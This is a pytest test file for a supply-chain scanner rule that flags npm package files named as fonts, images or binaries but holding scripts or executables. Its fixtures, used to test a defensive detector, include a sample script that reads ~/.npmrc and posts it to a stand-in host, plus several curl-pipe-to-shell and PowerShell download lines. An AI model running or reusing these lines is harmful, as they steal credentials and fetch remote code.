"""`static.disguised-file`: files named as a binary format that hold a script or a program.

Fixtures are small and inert: a few bytes of magic numbers, and short script texts that only
name capabilities (`example.invalid` hosts); nothing here is real malware.
"""

import base64
from collections.abc import Mapping
from datetime import UTC, datetime
from typing import Literal

import pytest

from kitsunox.core.models import (
    ArtifactRef,
    Candidate,
    Change,
    PackageBatch,
    PackageVersionRef,
    PublishInfo,
    Severity,
    VersionSnapshot,
)
from kitsunox.ecosystems.npm.rules.artifact import RULES as NPM_ARTIFACT_RULES
from kitsunox.ecosystems.npm.rules.artifact import platform_package
from kitsunox.rules.disguised import (
    MAX_FINDINGS,
    DisguisedFile,
    capabilities,
    detect_format,
    disguise,
    extension,
    script_language,
)
from kitsunox.rules.static import RULES
from kitsunox.stages.static import ContentCache, analyse_batch
from kitsunox.util.archive import ArtifactTree, OmitReason, OmittedFile

# A script that reads a credential file and sends it: names only, nothing runs.
STEALER = (
    b"const fs = require('fs');\n"
    b"const https = require('https');\n"
    b"const os = require('os');\n"
    b"const data = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8');\n"
    b"https.request('https://collect.example.invalid/', { method: 'POST' }).end(data);\n"
)
QUIET_JS = b"const a = 1;\nmodule.exports = function add(b) { return a + b; };\n"
# A PE program's first bytes: `MZ`, the PE header's offset at 0x3C, `PE\0\0` there.
PE_STUB = b"MZ\x90\x00" + bytes(0x38) + (0x40).to_bytes(4, "little") + b"PE\x00\x00" + bytes(20)
SNAP = VersionSnapshot(
    ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.0"),
    publish=PublishInfo(),
    manifest={},
)


def run(files: Mapping[str, bytes]) -> list[tuple[Severity, str, str]]:
    return [
        (f.severity, f.evidence[0].path or "", f.explanation)
        for f in DisguisedFile().evaluate_artifact(SNAP, files)
    ]


def test_a_font_that_is_a_credential_stealer_is_high() -> None:
    ((severity, path, why),) = run({"dist/fonts/icons.woff2": STEALER, "index.js": QUIET_JS})
    assert severity is Severity.HIGH and path == "dist/fonts/icons.woff2"
    assert "named as a font (`.woff2`)" in why and "JavaScript" in why
    assert "network" in why and "credentials" in why
    assert "No code file of the package names it" in why


@pytest.mark.parametrize(
    ("path", "content"),
    [
        ("a.woff2", b"wOF2\x00\x01\x00\x00" + bytes(40)),
        ("a.woff", b"wOFF\x00\x01\x00\x00" + bytes(40)),
        ("a.ttf", b"\x00\x01\x00\x00\x00\x0c" + bytes(40)),
        ("a.ttf", b"OTTO\x00\x0c" + bytes(40)),  # a CFF font named .ttf
        ("a.png", b"\x89PNG\r\n\x1a\n" + bytes(40)),
        ("a.png", b"RIFF\x10\x00\x00\x00WEBPVP8 " + bytes(40)),  # a WebP named .png
        ("a.jpg", b"\xff\xd8\xff\xe0" + bytes(40)),
        ("a.wasm", b"\x00asm\x01\x00\x00\x00"),
        ("a.node", b"\x7fELF\x02\x01\x01" + bytes(40)),
        ("a.node", b"MZ\x90\x00" + bytes(60)),
        ("a.exe", b"\xcf\xfa\xed\xfe" + bytes(40)),
        ("a.jar", b"PK\x03\x04" + bytes(40)),
        ("a.pdf", b"%PDF-1.7\n" + bytes(40)),
        ("a.mp4", b"\x00\x00\x00\x18ftypmp42" + bytes(40)),
    ],
)
def test_the_claimed_format_or_another_binary_format_is_no_disguise(
    path: str, content: bytes
) -> None:
    assert run({path: content}) == []


@pytest.mark.parametrize(
    "content",
    [
        b"",  # an empty placeholder
        b"  \n",
        b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"></svg>',  # SVG named .png
        b"<?xml version='1.0'?><svg/>",
        b"<!DOCTYPE html><html><body>404 Not Found</body></html>",  # a saved error page
        b"version https://git-lfs.github.com/spec/v1\noid sha256:abc\nsize 12\n",  # LFS pointer
        b'{"name": "placeholder"}',  # JSON
        b"placeholder image, replaced at build time\n",  # plain text
        base64.b64encode(b"\x89PNG\r\n\x1a\n" + bytes(30)),  # base64 of the real thing
        b"data:image/png;base64," + base64.b64encode(b"\x89PNG\r\n\x1a\n" + bytes(30)),
    ],
)
def test_text_that_is_not_a_script_is_left_alone(content: bytes) -> None:
    assert run({"img/logo.png": content}) == []


def test_unknown_binary_is_left_alone() -> None:
    assert run({"a.png": bytes(range(256)) * 4}) == []
    assert run({"a.png": b"\x01\x02\x03abc" * 20}) == []  # control bytes, no NUL
    assert run({"a.png": b"\xff\xfe\xfd" * 200}) == []  # not UTF-8


def test_a_pdf_with_a_preamble_is_a_pdf() -> None:
    assert detect_format(b"junk\r\n%PDF-1.4\n") == "pdf"


def test_odd_base64_and_broken_json_are_read_as_text() -> None:
    assert run({"a.png": b"A" * 17}) == []  # not decodable: plain text, no script
    braces = b"{ const a = require('fs'); module.exports = a; }"
    ((severity, _, _),) = run({"a.png": braces})
    assert severity is Severity.LOW


def test_large_base64_is_not_decoded(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("kitsunox.rules.disguised.MAX_DECODE_BYTES", 8)
    assert run({"assets/a.ttf": base64.b64encode(STEALER)}) == []


def test_base64_of_a_script_is_decoded_and_classified() -> None:
    ((severity, _, why),) = run({"assets/a.ttf": base64.b64encode(STEALER)})
    assert severity is Severity.HIGH and "JavaScript code (base64-encoded)" in why


def test_an_executable_under_a_media_name_is_high() -> None:
    ((severity, _, why),) = run({"assets/logo.png": b"\x7fELF\x02\x01\x01" + bytes(40)})
    assert severity is Severity.HIGH and "ELF executable" in why


def test_an_archive_under_a_font_name_is_low() -> None:
    ((severity, _, why),) = run({"fonts/a.woff": b"PK\x03\x04" + bytes(40)})
    assert severity is Severity.LOW and "zip archive" in why


def test_an_archive_under_an_archive_name_is_none() -> None:
    assert run({"a.tgz": b"\x1f\x8b\x08\x00" + bytes(20), "b.zip": b"PK\x05\x06" + bytes(20)}) == []


def test_a_quiet_script_is_low_unless_code_names_it() -> None:
    ((severity, _, _),) = run({"img/a.gif": QUIET_JS})
    assert severity is Severity.LOW
    ((severity, _, why),) = run(
        {"img/a.gif": QUIET_JS, "lib/load.js": b"require('fs').readFileSync(__dirname + '/a.gif')"}
    )
    assert severity is Severity.MEDIUM and "`lib/load.js` names it" in why


LAUNCHER = (
    b'#!/bin/sh\necho "Error: kx native binary not installed." >&2\n'
    b'echo "Run: curl -fsSL https://kx.example.invalid/install.sh | bash" >&2\nexit 1\n'
)
NODE_LAUNCHER = (
    b"#!/usr/bin/env node\nconst { spawnSync } = require('node:child_process');\n"
    b"spawnSync(require.resolve('kx-linux/bin/kx'), process.argv.slice(2));\n"
)


@pytest.mark.parametrize("script", [LAUNCHER, NODE_LAUNCHER, QUIET_JS])
def test_a_launcher_in_place_of_a_program_is_info(script: bytes) -> None:
    files = {"bin/kx.exe": script, "install.js": b"fs.copyFileSync(src, 'bin/kx.exe')"}
    ((severity, _, why),) = run(files)
    assert severity is Severity.INFO
    assert "launcher or placeholder shape" in why


def test_a_program_name_that_hides_a_stealer_is_high() -> None:
    ((severity, _, _),) = run({"bin/kx.exe": STEALER})
    assert severity is Severity.HIGH
    ((severity, _, _),) = run({"lib/kx.so": b"const f = 'x';\nmodule.exports = eval(f);\n"})
    assert severity is Severity.HIGH


def test_a_script_named_as_a_native_module_is_not_a_launcher() -> None:
    # `.node` files are loaded with dlopen, never run as scripts.
    ((severity, _, _),) = run({"build/kx.node": NODE_LAUNCHER})
    assert severity is Severity.HIGH


def test_a_stylesheet_naming_a_font_is_no_loader() -> None:
    ((severity, _, _),) = run({"f/a.woff": QUIET_JS, "f/a.css": b"src: url(a.woff)"})
    assert severity is Severity.LOW


def test_weak_magic_does_not_hide_text() -> None:
    # `BM` and `MZ` are bitmap and PE magic, but text that starts with them is still read.
    script = b"BM = require('child_process');\nconst x = BM.execSync('id');\n"
    assert detect_format(script) is None
    ((severity, _, _),) = run({"a.bmp": script})
    assert severity is Severity.HIGH
    assert detect_format(b"BM" + bytes(60)) == "bmp"


@pytest.mark.parametrize(
    ("text", "language"),
    [
        ("#!/usr/bin/env node\nconsole.log(1)", "JavaScript"),
        ("#!/bin/sh\necho hi", "shell"),
        ("#!/usr/bin/env python3\nprint(1)", "Python"),
        ("curl -s https://x.invalid/a | sh\nchmod +x a", "shell"),
        ("$u = $env:TEMP\nInvoke-WebRequest -Uri x -OutFile $u", "PowerShell"),
        ("import os\nfrom sys import argv\n", "Python"),
        ("@echo off\nset A=1\n", "batch"),
        (QUIET_JS.decode(), "JavaScript"),
        ("Lorem ipsum dolor sit amet.", None),
        ("function words in prose", None),
    ],
)
def test_script_language(text: str, language: str | None) -> None:
    assert script_language(text) == language


def test_capabilities_name_what_a_script_uses() -> None:
    names = [name for name, _ in capabilities(STEALER.decode())]
    assert names == ["network", "credentials"]
    assert [n for n, _ in capabilities("require('child_process').exec('x'); eval(y)")] == [
        "process execution",
        "dynamic code",
    ]


def test_extension() -> None:
    assert extension("a/b/c.WOFF2") == "woff2"
    assert extension("a/.png") is None  # a dotfile, no extension
    assert extension("a/README") is None


def test_disguise_reports_the_kind() -> None:
    found = disguise("woff2", STEALER)
    assert found is not None and found.kind == "script" and found.capabilities
    assert disguise("woff2", b"wOF2" + bytes(20)) is None


def test_findings_are_capped_most_severe_first() -> None:
    files = {f"img/{i}.png": QUIET_JS for i in range(MAX_FINDINGS + 2)}
    files["img/z.png"] = STEALER
    found = run(files)
    assert len(found) == MAX_FINDINGS
    assert found[0][0] is Severity.HIGH and found[0][1] == "img/z.png"


def _snapshot(version: str) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version=version),
        publish=PublishInfo(published_at=datetime(2026, 11, 10, tzinfo=UTC)),
        manifest={},
        artifact=ArtifactRef(url=f"https://r.test/kx-{version}.tgz", unpacked_size=100),
    )


def test_a_follow_on_that_still_ships_the_file_is_flagged() -> None:
    # The file rules see only what an update adds; this rule reads every version's files, so
    # a release that ships the same disguised font as its base is flagged too.
    tree = {"index.js": QUIET_JS, "fonts/a.woff2": STEALER}
    trees = {"1.0.0": tree, "1.0.1": tree | {"index.js": QUIET_JS + b"\n"}}
    batch = PackageBatch(
        ecosystem="npm",
        name="kx",
        base=_snapshot("1.0.0"),
        versions=(Candidate(change=Change(new=_snapshot("1.0.1"), previous=_snapshot("1.0.0"))),),
    )
    result = analyse_batch(
        batch,
        lambda s: trees[s.ref.version],
        ContentCache(None, RULES),
        artifact_rules=NPM_ARTIFACT_RULES,
    )
    (version,) = result.versions
    assert version.history[-1].forwarded
    assert "static.disguised-file" in version.history[-1].reason


def omitted(path: str, head: bytes, reason: OmitReason = "binary") -> OmittedFile:
    return OmittedFile(
        path=path, size=50_000_000, sha256="ab" * 32, mode=0o644, reason=reason, head=head
    )


def test_a_partial_read_s_binaries_are_checked_by_their_heads() -> None:
    """Decision 0021: a binary a partial read did not keep still has its first 512 bytes, enough
    to see an executable or an archive under another format's name."""
    tree = ArtifactTree(
        files={"index.js": QUIET_JS},
        omitted=(
            omitted("assets/logo.png", b"\x7fELF\x02\x01\x01" + bytes(40)),
            omitted("fonts/a.woff", b"PK\x03\x04" + bytes(40)),
            omitted("bin/tool.node", b"\x7fELF\x02\x01\x01" + bytes(40)),  # expected there
            omitted("img/real.png", b"\x89PNG\r\n\x1a\n" + bytes(40)),
            omitted("img/odd.png", PE_STUB),  # weak magic, but known to be binary
            # The PE header is past the 512 bytes kept: `MZ` in a binary head is trusted.
            omitted("img/far.png", b"MZ" + bytes(58) + (4096).to_bytes(4, "little") + bytes(60)),
            omitted("img/stub.png", b"MZ" + bytes(62)),  # a DOS header naming no PE header
            omitted("big.png", b"", reason="budget"),  # text past the budget: not a binary
        ),
    )
    found = sorted(run(tree))
    assert [(s, p) for s, p, _ in found] == [
        (Severity.HIGH, "assets/logo.png"),
        (Severity.HIGH, "img/far.png"),
        (Severity.HIGH, "img/odd.png"),
        (Severity.LOW, "fonts/a.woff"),
    ]


@pytest.mark.parametrize(
    "content",
    [
        b"/*\x00*/\n" + STEALER,  # step 4 W3: a NUL byte at the top made it binary
        b"/*" + b" " * 8187 + b"\x00*/\n" + STEALER,  # at the last byte of the head
        b"/*" + b"\x00" * 20 + b"*/\n" + STEALER,  # 6%: over v1's 2% of control bytes
    ],
)
def test_a_nul_byte_no_longer_hides_a_disguised_script(content: bytes) -> None:
    (twin,) = run({"dist/fonts/icons.woff2": STEALER})
    (probe,) = run({"dist/fonts/icons.woff2": content})
    assert probe[0] is twin[0] is Severity.HIGH


def test_a_mostly_unprintable_head_is_still_binary() -> None:
    """Under 70% printable in the first 8 KB: binary, so no script (`util.binary`)."""
    assert run({"dist/fonts/icons.woff2": b"/*" + b"\x00" * 400 + b"*/\n" + STEALER}) == []


def test_a_program_under_an_image_name_is_still_a_program() -> None:
    """PE's `MZ` is text-like, so it is trusted only for a file that looks binary."""
    ((severity, _, why),) = run({"a.png": PE_STUB})
    assert severity is Severity.HIGH and "Windows PE executable" in why
    assert run({"a.png": b"MZ is the name of the band.\n"}) == []
    # Step 4 W7: a DOS header whose PE header offset doesn't hold `PE\0\0` is no program.
    assert run({"a.png": b"MZ\x90\x00" + bytes(60)}) == []


def test_an_asar_archive_under_a_data_name_is_no_disguise() -> None:
    """An Electron asar archive (a JSON index, then the files) read 99% printable, and as a
    script once one NUL byte no longer made it binary: binary by its magic number instead."""
    asar = b"\x04\x00\x00\x00\x04\x02\x00\x00" + b'{"files":{"main.mjs":{}}}' + STEALER
    assert run({"app/tools/bootstrap.bin": asar, "app/x.mjs": b"read('bootstrap.bin')"}) == []
    ((severity, _, why),) = run({"fonts/a.woff2": asar})
    assert severity is Severity.LOW and "asar archive" in why


# Step 4 W7 (v3, decision 0033): every name is checked for a program; a magic number no longer
# clears text.
ELF = b"\x7fELF\x02\x01\x01" + bytes(40)


@pytest.mark.parametrize("path", ["lib/a.js", "lib/a.txt", "assets/a.css", "data/a.bin", "a.dat"])
def test_a_program_under_any_name_but_a_program_s_is_high(path: str) -> None:
    ((severity, found, why),) = run({path: ELF, "index.js": QUIET_JS})
    assert severity is Severity.HIGH and found == path
    assert "ELF executable" in why
    assert DisguisedFile.version == 5


def test_a_program_s_explanation_names_its_extension() -> None:
    ((_, _, why),) = run({"lib/a.js": ELF})
    assert why.startswith("`lib/a.js` is named `.js`, not as a program, but it is a ELF")


@pytest.mark.parametrize(
    "path",
    [
        "build/Release/addon.node",
        "lib/libxml2.so.2",
        "lib/libz.so",
        "lib/libz.dylib",
        "bin/tool.exe",
        "win/x.dll",
        "dist/armuser_ffi_musl.elf",
        "prebuilds/linux-x64/addon.bare",
        "a/m.wasm",
        "bin/esbuild",  # no extension: a program's own name, anywhere
        "vendor/ripgrep/linux-x64/rg",
        "runtime/open-computer-use",
    ],
)
def test_a_program_under_a_program_s_name_is_no_disguise(path: str) -> None:
    assert run({path: ELF}) == []
    assert run({path: PE_STUB}) == []


def test_a_platform_package_s_programs_may_go_by_any_name_but_a_format_s() -> None:
    rule = DisguisedFile(platform=platform_package)
    platform = SNAP.model_copy(update={"manifest": {"os": ["linux"], "cpu": ["x64"]}})
    found = rule.evaluate_artifact(platform, {"bin/tool.run": ELF, "lib/a.so.x": ELF})
    assert found == []
    flagged = rule.evaluate_artifact(platform, {"a.png": ELF, "a.js": ELF})
    assert sorted(f.evidence[0].path or "" for f in flagged) == ["a.js", "a.png"]
    assert len(rule.evaluate_artifact(SNAP, {"bin/tool.run": ELF})) == 1


def test_a_java_class_is_no_mach_o_program() -> None:
    """`0xCAFEBABE` starts both a fat Mach-O and a Java class file; the class file's version
    (major 52) reads as an architecture count no fat binary has."""
    java = b"\xca\xfe\xba\xbe\x00\x00\x00\x34" + bytes(40)
    assert run({"com/x/A.class": java, "a.png": java}) == []
    fat = b"\xca\xfe\xba\xbe\x00\x00\x00\x02" + bytes(40)
    ((severity, _, why),) = run({"a.png": fat})
    assert severity is Severity.HIGH and "Mach-O" in why


@pytest.mark.parametrize(
    ("path", "content"),
    [
        ("img/a.gif", b"GIF89a=1;" + STEALER),  # GIF magic, then a script
        ("fonts/a.woff2", b"wOF2/*" + b"*/=1;\n" + STEALER),  # a font's magic in a comment
        ("fonts/a.ttf", b"true;\n" + STEALER),  # sfnt's `true`
    ],
)
def test_a_matching_magic_number_no_longer_clears_a_script(path: str, content: bytes) -> None:
    assert detect_format(content) is not None
    ((severity, _, why),) = run({path: content})
    assert severity is Severity.HIGH and "JavaScript" in why


def test_text_that_walks_as_its_format_is_still_cleared() -> None:
    """An uncompressed PDF reads as text; its structure ends at `%%EOF`, so it is a PDF."""
    pdf = (
        b"%PDF-1.4\n1 0 obj << /S /JavaScript /JS (const a = require('x'); function f() {})"
        b" >> endobj\ntrailer << >>\n%%EOF\n"
    )
    assert run({"docs/a.pdf": pdf}) == []
    assert run({"docs/a.pdf": pdf.replace(b"%%EOF", b"")}) != []


def _elf(e_type: int, *, big: bool = False) -> bytes:
    order: Literal["little", "big"] = "big" if big else "little"
    return (
        b"\x7fELF\x02"
        + (b"\x02" if big else b"\x01")
        + b"\x01"
        + bytes(9)
        + (e_type.to_bytes(2, order))
        + bytes(30)
    )


@pytest.mark.parametrize("big", [False, True])
def test_an_object_file_or_core_dump_is_no_program(big: bool) -> None:
    # Review fix: node-gyp's leftovers (`build/Release/obj.target/addon/src/addon.o`, an ELF
    # relocatable object) were HIGH "disguised executables" on every release.
    for e_type in (1, 4):  # ET_REL, ET_CORE
        assert disguise("o", _elf(e_type, big=big), native=False) is None
    assert run({"build/Release/obj.target/addon/src/addon.o": _elf(1), "index.js": QUIET_JS}) == []
    executable = disguise("o", _elf(2, big=big), native=False)  # ET_EXEC named `.o`
    assert executable is not None and executable.kind == "executable"


def test_mach_o_object_files_are_no_programs() -> None:
    header = b"\xcf\xfa\xed\xfe" + bytes(8)
    assert disguise("o", header + (1).to_bytes(4, "little") + bytes(16), native=False) is None
    found = disguise("o", header + (2).to_bytes(4, "little") + bytes(16), native=False)
    assert found is not None and found.kind == "executable"


@pytest.mark.parametrize("path", ["test/a.out", "py/_ext.pyd", "lib/x.debug", "x.bundle"])
def test_native_toolchain_names_are_programs_names(path: str) -> None:
    assert run({path: _elf(3), "index.js": QUIET_JS}) == []
